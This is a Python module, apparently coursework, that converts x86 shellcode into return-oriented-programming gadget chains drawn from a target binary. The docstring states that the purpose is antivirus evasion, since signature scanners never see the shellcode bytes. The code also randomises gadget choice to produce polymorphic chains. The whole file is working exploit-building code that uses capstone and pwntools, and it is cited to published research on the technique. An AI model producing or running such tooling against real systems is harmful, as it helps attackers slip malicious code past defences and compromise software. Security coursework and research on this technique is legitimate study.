"""
M4: shellcode_to_rop(binary, shellcode, rng=None) -> bytes

Translates a hand-written x86 shellcode, instruction by instruction, into
an equivalent sequence of gadget addresses from the target binary -- the
technique described in Ntantogian, Poulios, Karopoulos & Xenakis,
"Transforming Malicious Code to ROP Gadgets for Antivirus Evasion," IET
Information Security 13(6), 2019 (the tool in that paper is called
ROPInjector). The point of the technique is that the resulting ROP chain
never contains the shellcode's own bytes in executable form -- only
addresses already present in the legitimate target binary -- so a
byte-signature scanner looking for the shellcode itself finds nothing.

Scope: a working subset, not a general shellcode-to-ROP compiler (per the
coursework roadmap). Supported instruction shapes:
  mov <reg>, <imm32>
  mov <reg>, <reg>
  xor <reg>, <reg>              (same register both operands -- zeroing idiom)
  inc eax                       (same gadget M2 uses for the syscall number,
                                   needed because small immediates like 11
                                   usually contain null bytes when popped
                                   directly)
  mov dword ptr [<reg>], <reg>  (only the specific register pair the target
                                   binary actually has a write-what-where
                                   gadget for -- see gadgets.py)
  int 0x80
Anything else raises ChainError naming the unsupported instruction, rather
than silently producing a wrong chain.

Consecutive "mov <reg>, <imm32>" instructions are batched into one group
and resolved together (combined pop gadget first, individual pops with
mutual clobber-avoidance as a fallback), the same way execve_chain.py sets
ebx/ecx/edx together: translating them one at a time would let a later
instruction's pop gadget silently re-clobber a register an earlier
instruction in the same group had already set correctly, if those
registers are only ever popped together on this binary.

M8 (polymorphic chains): every gadget selection here goes through
execve_chain.py's own randomized selection helpers (_pick_random,
_find_pop_seq, _find_pop_seq_for_all, _emit_pop_seq, _emit_pop_seq_multi)
rather than duplicating selection logic -- so the segment-register
exclusion and the one known-bad xor_self address already fixed there for
M2 apply here automatically, with no separate verification pass needed on
this file's own selection logic. rng=None defaults to a fresh
random.Random(); pass an explicit seed for a reproducible variant. Pass
trace=[] to record (role, gadget) pairs for every pick, same debugging
aid build_execve_chain offers.
"""
import random
import struct
from capstone import Cs, CS_ARCH_X86, CS_MODE_32
from capstone.x86 import X86_OP_REG, X86_OP_IMM, X86_OP_MEM
from pwn import ELF

from gadgets import find_gadgets
from execve_chain import (
    ChainError, _pick_random, _find_pop_seq, _emit_pop_seq,
    _find_pop_seq_for_all, _emit_pop_seq_multi,
)


def shellcode_to_rop(binary_path, shellcode, rng=None, trace=None):
    if rng is None:
        rng = random.Random()

    elf = ELF(binary_path, checksec=False)
    gadgets = find_gadgets(elf)

    md = Cs(CS_ARCH_X86, CS_MODE_32)
    md.detail = True
    insns = list(md.disasm(shellcode, 0x0))

    parts = []
    i = 0
    while i < len(insns):
        run = _collect_mov_imm_run(insns, i)
        if len(run) >= 2:
            parts.append(_translate_mov_imm_run(run, gadgets, md, rng, trace))
            i += len(run)
        else:
            parts.append(_translate(insns[i], gadgets, md, rng, trace))
            i += 1
    return b''.join(parts)


def _is_mov_imm(ins):
    ops = ins.operands
    return (ins.mnemonic == 'mov' and len(ops) == 2
            and ops[0].type == X86_OP_REG and ops[1].type == X86_OP_IMM)


def _collect_mov_imm_run(insns, start):
    run = []
    i = start
    while i < len(insns) and _is_mov_imm(insns[i]):
        run.append(insns[i])
        i += 1
    return run


def _translate_mov_imm_run(run, gadgets, md, rng, trace):
    value_map = {}
    for ins in run:
        reg = md.reg_name(ins.operands[0].reg)
        imm = ins.operands[1].imm & 0xffffffff
        value_map[reg] = imm  # later instruction in the run wins, same as real execution

    regs_needed = set(value_map.keys())
    parts = []

    combo = _find_pop_seq_for_all(gadgets['popn'], regs_needed, rng)
    if combo:
        if trace is not None:
            trace.append((f'mov_imm_run_combo{sorted(regs_needed)}', combo))
        _emit_pop_seq_multi(parts, combo, value_map, rng)
        return b''.join(parts)

    for reg, val in value_map.items():
        avoid = regs_needed - {reg}
        pop_seq = _find_pop_seq(gadgets['popn'], reg, rng, avoid=avoid)
        if not pop_seq:
            raise ChainError(
                f"no pop gadget for register {reg} that avoids clobbering "
                f"{sorted(avoid)} (needed together in the same mov-immediate run)")
        if trace is not None:
            trace.append((f'mov_imm_run_separate:{reg}', pop_seq))
        _emit_pop_seq(parts, pop_seq, reg, val, rng)
    return b''.join(parts)


def _translate(ins, gadgets, md, rng, trace):
    ops = ins.operands

    # mov <reg>, <imm32>  (a lone one, not part of a batched run)
    if ins.mnemonic == 'mov' and len(ops) == 2 \
       and ops[0].type == X86_OP_REG and ops[1].type == X86_OP_IMM:
        reg = md.reg_name(ops[0].reg)
        imm = ops[1].imm & 0xffffffff
        pop_seq = _find_pop_seq(gadgets['popn'], reg, rng)
        if not pop_seq:
            raise ChainError(f"no pop gadget for register {reg} "
                              f"(needed for `mov {reg}, {hex(imm)}`)")
        if trace is not None:
            trace.append((f'mov_imm:{reg}', pop_seq))
        parts = []
        _emit_pop_seq(parts, pop_seq, reg, imm, rng)
        return b''.join(parts)

    # mov <reg>, <reg>
    if ins.mnemonic == 'mov' and len(ops) == 2 \
       and ops[0].type == X86_OP_REG and ops[1].type == X86_OP_REG:
        dst = md.reg_name(ops[0].reg)
        src = md.reg_name(ops[1].reg)
        g = _pick_random(gadgets.get('mov_reg', []), rng, dst=dst, src=src)
        if not g:
            raise ChainError(f"no `mov {dst}, {src} ; ret` gadget available")
        if trace is not None:
            trace.append((f'mov_reg:{dst},{src}', g))
        return struct.pack('<I', g['addr'])

    # xor <reg>, <reg>  (same register -- zeroing idiom)
    if ins.mnemonic == 'xor' and len(ops) == 2 \
       and ops[0].type == X86_OP_REG and ops[1].type == X86_OP_REG \
       and ops[0].reg == ops[1].reg:
        reg = md.reg_name(ops[0].reg)
        g = _pick_random(gadgets['xor_self'], rng, reg=reg)
        if not g:
            raise ChainError(f"no `xor {reg}, {reg} ; ret` gadget available")
        if trace is not None:
            trace.append((f'xor_self:{reg}', g))
        return struct.pack('<I', g['addr'])

    # inc eax
    if ins.mnemonic == 'inc' and len(ops) == 1 and ops[0].type == X86_OP_REG:
        reg = md.reg_name(ops[0].reg)
        if reg == 'eax' and gadgets['inc_eax']:
            g = rng.choice(gadgets['inc_eax'])
            if trace is not None:
                trace.append(('inc_eax', g))
            return struct.pack('<I', g['addr'])
        raise ChainError(f"no `inc {reg} ; ret` gadget available")

    # mov dword ptr [<reg>], <reg>  (write-what-where, zero displacement)
    if ins.mnemonic == 'mov' and len(ops) == 2 \
       and ops[0].type == X86_OP_MEM and ops[1].type == X86_OP_REG \
       and ops[0].mem.base != 0 and ops[0].mem.disp == 0 and ops[0].mem.index == 0:
        dst = md.reg_name(ops[0].mem.base)
        src = md.reg_name(ops[1].reg)
        g = _pick_random(gadgets['write'], rng, dst=dst, src=src)
        if not g:
            available = [(w['dst'], w['src']) for w in gadgets['write']]
            raise ChainError(f"no `mov [{dst}], {src} ; ret` write gadget "
                              f"available on this binary (it only has: {available})")
        if trace is not None:
            trace.append((f'write:{dst}<-{src}', g))
        return struct.pack('<I', g['addr'])

    # int 0x80
    if ins.mnemonic == 'int' and ins.op_str in ('0x80', '128'):
        if not gadgets['int80']:
            raise ChainError("no `int 0x80` found in this binary")
        g = rng.choice(gadgets['int80'])
        if trace is not None:
            trace.append(('int80', g))
        return struct.pack('<I', g)

    raise ChainError(f"unsupported instruction: {ins.mnemonic} {ins.op_str} "
                      f"(shellcode_to_rop only translates mov/xor/inc/int 0x80 "
                      f"in this subset)")
